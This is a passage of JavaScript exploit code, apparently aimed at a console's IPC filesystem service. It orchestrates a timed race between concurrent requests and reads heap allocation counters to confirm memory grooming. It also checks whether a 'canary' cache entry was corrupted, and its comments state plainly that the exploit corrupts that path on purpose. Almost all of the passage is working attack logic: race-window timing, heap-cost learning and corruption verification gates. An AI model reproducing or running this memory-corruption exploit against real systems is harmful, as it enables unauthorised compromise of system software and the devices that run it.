    var sev = Number(read32(gates.sampledEarlyHole)) >>> 0;
    var ssv = Number(read32(gates.spacingDecision)) >>> 0;
    var triggerAborted = scv !== 0 || sev !== 0 || ssv !== 0;

    var protectedDone = config.protectedRoles.filter(function(role) {
        return Number(read8(gates.roleDoneFlags + BigInt(role))) !== 0;
    }).length;

    var pinSent = roleSendCode(waveData.frames, 9, pinSendIndex) === 0;
    var pinReply;

    if (pinSent) {
        pinReply = cmifReply(pinPkt);
    } else {
        pinReply = { result: 0xFFFFFFFF, moves: [], copies: [] };
    }

    var pinShapeOk = pinReply.result === 0 && (!createPinThisWave ||
        (pinReply.copies.length === 0 && pinReply.moves.length === 1));

    if (createPinThisWave && pinShapeOk) {
        pinHandle = pinReply.moves[0];
    }

    if (createPinThisWave && !pinShapeOk) {
        for (var ph = 0; ph < pinReply.moves.length; ph++) {
            closeHandle(pinReply.moves[ph]);
        }
        for (var ph = 0; ph < pinReply.copies.length; ph++) {
            closeHandle(pinReply.copies[ph]);
        }
    }

    var clearReply;

    if (roleSendCode(waveData.frames, 9, clearSendIndex) === 0) {
        clearReply = cmifReply(clearPkt);
    } else {
        clearReply = { result: 0xFFFFFFFF };
    }

    var preReply;

    if (roleSendCode(waveData.frames, 9, preSendIndex) === 0) {
        preReply = cmifReply(prePkt);
    } else {
        preReply = { result: 0xFFFFFFFF };
    }

    var preStats = null;

    if (preReply.result === 0) {
        preStats = [];
        for (var pi = 0; pi < 16; pi++) {
            preStats.push(Number(read64(prePkt + BigInt(preReply.data + pi * 8))));
        }
    }

    var afterStats = readAllocationCounters(rootSession, pktBuf);
    var preReleaseUsed = group.held && preStats
        ? group.held[5] - preStats[5] : null;
    var preProbeStart = preSendIndex > 0
        ? readFrameResult(waveData.frames[9].frame, preSendIndex - 1)
        : FRAME_SENTINEL;
    var preProbeEnd = preSendIndex >= 0
        ? readFrameResult(waveData.frames[9].frame, preSendIndex + 1)
        : FRAME_SENTINEL;
    var preProbeTimingMeasured = preProbeStart !== FRAME_SENTINEL &&
        preProbeEnd !== FRAME_SENTINEL;
    var preProbeTiming = {
        startOffsetUs: preProbeTimingMeasured && trigSpan
            ? ticksToUs(preProbeStart - trigSpan.start) : null,
        durationUs: preProbeTimingMeasured
            ? ticksToUs(preProbeEnd - preProbeStart) : null
    };

    /*
     * W9 sends pin/clear/pre inside the race window, so their round trips sample the
     * server load at the critical moment. The TICK steps around each SEND already store
     * the timestamps, and this only reads them back.
     */
    var probeDurationUs = function(sendIndex) {
        if (sendIndex < 0) {
            return null;
        }

        var start = readFrameResult(waveData.frames[9].frame, sendIndex - 1);
        var end = readFrameResult(waveData.frames[9].frame, sendIndex + 1);

        if (start === FRAME_SENTINEL || end === FRAME_SENTINEL) {
            return null;
        }

        return ticksToUs(end - start);
    };
    var pinPersistentBytes = createPinThisWave && afterStats && group.before
        ? group.before[5] - afterStats[5] : null;

    /*
     * The pin-cost gate is the one gate that cannot stay a comparison against the file: on a
     * build whose pin costs another size, the configured figure is wrong from the first wave
     * and every wave would be rejected on a number the run measures but can never match. The
     * rule (two identical readings, then locked) lives in config.mjs so it can be tested
     * without a console; on the calibrated build the prior matches and nothing moves.
     */
    var pinCostPrior = config.PINNING_ALLOCATION_BYTES;
    var pinCost = createPinThisWave
        ? learnPinCost(config, pinPersistentBytes)
        : {ok: true, learned: false, pending: false};
    var pinCostOk = pinCost.ok === true;
    var pinCostLearned = pinCost.learned === true;
    var pinCostPending = pinCost.pending === true;

    var restored = Boolean(afterStats && group.before &&
        Math.abs(afterStats[5] +
            (createPinThisWave ? config.PINNING_ALLOCATION_BYTES : 0) -
            group.before[5]) <= config.HEAP_JITTER_BYTES);

    var sendCodes = [];
    for (var ci = 0; ci < sendIndices.length; ci++) {
        sendCodes.push(roleSendCode(waveData.frames, ci, sendIndices[ci]));
    }
    var transportOk = sendCodes.filter(function(c) {
        return c === 0;
    }).length;
    /*
     * A collapsed copy wave answers in its own packets, not in the shipped REQ slot, so the
     * caller hands the replies it read from those packets. Without the override every carrier
     * read 0 and the tail gate refused a copy that had already succeeded (measured
     * 2026-12-12: the packet holds SFCO plus 0x320002 while REQ[role] answers 0).
     */
    var resultPackets = input.resultPackets || null;
    var resultAt = function(index) {
        if (sendCodes[index] !== 0) {
            return 0xFFFFFFFF;
        }

        if (resultPackets && resultPackets[index] !== undefined && resultPackets[index]) {
            return (Number(read32(resultPackets[index] + 0x18n)) >>> 0) & 0x3FFFFF;
        }

        return Number(cmifReply(REQ[index]).result) >>> 0;
    };
    var typeAt = function(index, result) {
        if (result !== 0 || sendCodes[index] !== 0) {
            return -1;
        }

        var reply = cmifReply(REQ[index]);
        return Number(read32(REQ[index] + BigInt(reply.data))) >>> 0;
    };

    /*
     * A slot can be a guard or a filler depending on the dose, so the expected 0x202 reply is
     * driven by GUARD_ROLES: both kinds fail the same way on absent paths, but the filler list
     * must not claim a slot the guard list already owns. The path roles come from the payload
     * layout, not from a fixed list, because a safe shot may lend one of those slots to the dose.
     */
    var waveGuardRoles = config.GUARD_ROLES || [10, 11];
    var wavePathRoles = (Array.isArray(config.FRAGMENT_ROLES) ? config.FRAGMENT_ROLES : [2, 3, 4, 5])
        .concat(Array.isArray(config.SPARE_PATH_ROLES) ? config.SPARE_PATH_ROLES : []);

    var commitResult = resultAt(0);
    var readResult = resultAt(1);
    /*
     * The tail gate reads the roles that actually carry a path piece. Naming slots 2 to 5
     * assumed the four-fragment payload; a slot lent to the dose answers with a rename's 0x202
     * instead of a tail, and the gate would fail by construction.
     */
    var tailResults = wavePathRoles.map(resultAt);
    var canaryResult = resultAt(6);
    var canaryType = typeAt(6, canaryResult);
    var triggerResult = resultAt(12);
    var fillerRoles = [7, 8].filter(function(role) {
        return config.workerRoles.indexOf(role) >= 0 &&
            waveGuardRoles.indexOf(role) < 0;
    });
    var fillerResults = fillerRoles.map(resultAt);
    var guardRoles = waveGuardRoles.filter(function(role) {
        return config.workerRoles.indexOf(role) >= 0;
    });
    var guardResults = guardRoles.map(resultAt);
    var health = queryCanaryHealth({canaryPath, savedHandle, setupPath, setupPkt});

    var canaryStart = readFrameResult(waveData.frames[6].frame, sendIndices[6] - 1);
    var canaryEnd = readFrameResult(waveData.frames[6].frame, sendIndices[6] + 1);
    var pinStart = readFrameResult(waveData.frames[9].frame, pinSendIndex - 1);
    var pinEnd = readFrameResult(waveData.frames[9].frame, pinSendIndex + 1);
    var pinWindowMeasured = createPinThisWave &&
        canaryStart !== FRAME_SENTINEL && canaryEnd !== FRAME_SENTINEL &&
        pinStart !== FRAME_SENTINEL && pinEnd !== FRAME_SENTINEL;
    var pinWindowOk = pinWindowMeasured &&
        canaryStart < pinStart && pinEnd < canaryEnd;
    var pinStartOffsetUs = pinWindowMeasured
        ? ticksToUs(pinStart - canaryStart) : null;
    var pinEndMarginUs = pinWindowMeasured
        ? ticksToUs(canaryEnd - pinEnd) : null;

    /*
     * The bottleneck read is the other span a pin can be measured against. The gate below
     * still uses the canary, because shortening the canary path would shorten the window the
     * pin has to fit inside. This figure is measurement only, so the logs can say whether
     * the two references agree before either one moves.
     */
    var bottleneckIndex = sendIndices[1];
    var bottleneckStart = bottleneckIndex >= 0
        ? readFrameResult(waveData.frames[1].frame, bottleneckIndex - 1) : FRAME_SENTINEL;
    var bottleneckEnd = bottleneckIndex >= 0
        ? readFrameResult(waveData.frames[1].frame, bottleneckIndex + 1) : FRAME_SENTINEL;
    var bottleneckWindowMeasured = createPinThisWave &&
        bottleneckStart !== FRAME_SENTINEL && bottleneckEnd !== FRAME_SENTINEL &&
        pinStart !== FRAME_SENTINEL && pinEnd !== FRAME_SENTINEL;
    var bottleneckWindowOk = bottleneckWindowMeasured &&
        bottleneckStart < pinStart && pinEnd < bottleneckEnd;
    var bottleneckStartOffsetUs = bottleneckWindowMeasured
        ? ticksToUs(pinStart - bottleneckStart) : null;
    var bottleneckEndMarginUs = bottleneckWindowMeasured
        ? ticksToUs(bottleneckEnd - pinEnd) : null;

    if (createPinThisWave) {
        pinFirstWaveQualified = pinShapeOk && pinWindowOk && pinCostOk && restored;
    }

    var changedPaths = [];

    if (canaryResult !== 0 || canaryType !== 1) {
        changedPaths.push("canary");
    }

    for (var fi = 0; fi < fillerResults.length; fi++) {
        if (canonicalResultCode(fillerResults[fi]) !== 0x202) {
            changedPaths.push(config.roleLabels[fillerRoles[fi]]);
        }
    }
    for (var gi = 0; gi < guardResults.length; gi++) {
        if (canonicalResultCode(guardResults[gi]) !== 0x202) {
            changedPaths.push(config.roleLabels[guardRoles[gi]]);
        }
    }

    var tailsExpected = tailResults.every(function(r) {
        return r !== 0xFFFFFFFF && (r & 0x3FFFFF) === 0x00320002;
    });
    var reservationExpected = group.reserved === 59 &&
        group.failures.length === 0 && group.outer !== 0;
    var releaseWasSent = sendCodes[9] === 0;
    var isCacheCopyProfile = profile.indexOf("cache") === 0;
    var pathsExpected = fillerResults.every(function(r) {
        var canonical = canonicalResultCode(r);
        return canonical === 0x202 ||
            (isCacheCopyProfile && canonical === 0x2EEA02);
    }) && guardResults.every(function(r) {
        return canonicalResultCode(r) === 0x202;
    });

    var postCanaryHealthy = health.transport === 0 &&
        health.result === 0 && health.type === 1;
    var triggerCanonical = triggerResult & 0x3FFFFF;

    /*
     * The wave may carry one more role than the production list (the candidate read), so the
     * three worker gates compare against the count of the roles that wave launched.
     */
    var expectedWorkers = Number.isSafeInteger(input.expectedWorkers)
        ? input.expectedWorkers : config.WORKER_COUNT;

    var wc = checkWindow({
        reservation: reservationExpected,
        "workers-done": wave.done === expectedWorkers,
        transport: transportOk === expectedWorkers,
        "workers-join": wave.joined === expectedWorkers,
        "protected": protectedDone === config.protectedRoles.length,
        "release-sent": releaseWasSent,
        signal: Number(wave.signalResult) === 0,
        "trig-span": Boolean(trigSpan),
        "shape": overlap.shapeCount === config.OVERLAP_COUNT,
        /*
         * The margin answers "is the guard still in flight when the bottleneck returns". A
         * collapsed wave measures that through `dose` instead, slot by slot, at the trigger's
         * start: when every slot is live the margin has nothing left to prove, and its tick
         * pair is not readable in that frame (measured 2026-12-12: 861 706 429 us).
         */
        "margin>=300": overlap.receiveMarginUs !== null &&
            overlap.receiveMarginUs >= 300 ||
            (input.collapsedCopies === true && dose.liveCount === dose.guardCount &&
                dose.guardCount > 0),
        "no-abort": !triggerAborted,
        tails: tailsExpected,
        commit: commitResult === 0,
        read: readResult === 0,
        paths: pathsExpected,
        "pin-shape": pinShapeOk,
        "clear-ok": clearReply.result === 0,
        "pre-ok": preReply.result === 0,
        "heap-restore": restored,
        "pin-cost": pinCostOk,
        "pin-window": !createPinThisWave || pinWindowOk,
        "pin-1st": pinFirstWaveQualified,
        "pre-release": preReleaseUsed !== null &&
            preReleaseUsed >= config.WINDOW_MINIMUM_CACHE_HELD
    });
    return {
        shape: overlap.shapeCount,
        shapeMissing: overlap.shapeMissing.slice(),
        margin: overlap.receiveMarginUs !== null
            ? overlap.receiveMarginUs.toFixed(0) : null,
        /*
         * The unclamped figure and the slot it came from. An unmeasured margin is a measurement
         * hole, and the raw value says which: a minute-long figure means a stale slot, while a
         * small negative one means the tightest guard simply started last.
         */
        marginUsRaw: overlap.marginUsRaw !== undefined
            ? overlap.marginUsRaw : overlap.receiveMarginUs,
        marginSpan: overlap.marginSpan || null,
        marginSlackUs: overlap.receiveMarginUs !== null
            ? overlap.receiveMarginUs - 300 : null,
        preReleaseSlackBytes: preReleaseUsed !== null
            ? preReleaseUsed - config.WINDOW_MINIMUM_CACHE_HELD : null,
        window: wc.ok,
        rejections: wc.rejections,
        sendCodes: sendCodes,
        cacheCounter5: {
            before: group.before ? group.before[5] : null,
            held: group.held ? group.held[5] : null,
            pre: preStats ? preStats[5] : null,
            after: afterStats ? afterStats[5] : null
        },

        /*
         * The full 16-field MemoryReportInfo vectors. Peaks clear on read, so each
         * window describes after the fact what happened inside it.
         *
         * Field map: 0-2 pooled buffer (Commit pressure), 3-4 and 9 buffer manager
         * (content cache), 5 exp heap, 6 and 10 buffer pool, 7-8 patrol read
         * (background activity), 11 async pooled failures.
         */
        counterVector: {
            before: group.before || null,
            held: group.held || null,
            pre: preStats,
            after: afterStats
        },
        w9Probes: {
            pinUs: probeDurationUs(pinSendIndex),
            clearUs: probeDurationUs(clearSendIndex),
            preUs: probeDurationUs(preSendIndex)
        },
        preProbeTiming: preProbeTiming,
        commitResult: commitResult,
        readResult: readResult,
        tailResults: tailResults,
        roleTimings: roleTimings,
        dose: dose,
        canaryType: canaryType,
        canaryResult: canaryResult,
        postCanaryHealth: {
            transport: health.transport,
            result: health.result,
            type: health.type,
            healthy: postCanaryHealthy
        },
        guardSamples: {
            completed: scv,
            earlyHole: sev,
            spacing: ssv
        },
        /*
         * Keyed by the labels of the slots that actually ran, so a borrowed guard slot is
         * reported under its own name instead of being dropped from the diagnostics.
         */
        pathReplyResults: fillerRoles.concat(guardRoles).reduce(function (out, role, index) {
            var results = index < fillerRoles.length ? fillerResults : guardResults;
            var offset = index < fillerRoles.length ? index : index - fillerRoles.length;

            out[config.roleLabels[role]] = results[offset];
            return out;
        }, {}),
        renameInputDiagnostics: renameInputDiagnostics,
        pinDiagnostics: {
            created: createPinThisWave,
            result: pinReply.result,
            moves: pinReply.moves.length,
            copies: pinReply.copies.length,
            persistentBytes: pinPersistentBytes,
            expectedBytes: config.PINNING_ALLOCATION_BYTES,
            priorBytes: pinCostPrior,
            learned: pinCostLearned,
            pending: pinCostPending,
            locked: config.PINNING_COST_LOCKED === true,
            shapeOk: pinShapeOk,
            costOk: pinCostOk,
            windowMeasured: pinWindowMeasured,
            windowOk: pinWindowOk,
            bottleneckWindowMeasured: bottleneckWindowMeasured,
            bottleneckWindowOk: bottleneckWindowOk,
            bottleneckStartOffsetUs: bottleneckStartOffsetUs,
            bottleneckEndMarginUs: bottleneckEndMarginUs,
            startOffsetUs: pinStartOffsetUs,
            endMarginUs: pinEndMarginUs,
            restored: restored
        },
        changedPaths: changedPaths,
        /*
         * The canary is a scratch path this exploit corrupts on purpose, and the filler covers
         * everything between the write base and the copy position, so any CacheEntry type field
         * in that span flips it. A flip is therefore a diagnostic about the span, not a hazard:
         * `blockingPaths` keeps only the paths a wave must leave alone.
         *
         * A type change and a failed read are different events, and the union hid which one a
         * wave produced: the type change witnesses where the span landed, the failed read does
         * not. The path gate keeps the union, the placement statistics use the split.
         */
        canaryTypeChanged: canaryResult === 0 && canaryType !== 1,
        canaryReadFailed: canaryResult !== 0,
        canaryFlipped: canaryResult !== 0 || canaryType !== 1,
        blockingPaths: changedPaths.filter(function(name) {
            return name !== "canary";
        }),
        preReleaseUsed: preReleaseUsed,
        triggerAborted: triggerAborted,
        triggerResult: triggerResult,
        triggerCanonical: triggerCanonical,
        canaryRedirect: canaryResult === 0 && canaryType === 0 &&
            changedPaths.length === 1 && changedPaths[0] === "canary",
        pinHandle: pinHandle,
        pinFirstWaveQualified: pinFirstWaveQualified
    };
}

function isScheduledWorker(roleIndex) {
    return roleIndex === 0 || (roleIndex >= 2 && roleIndex <= 8) ||
        roleIndex === 10 || roleIndex === 11;
}
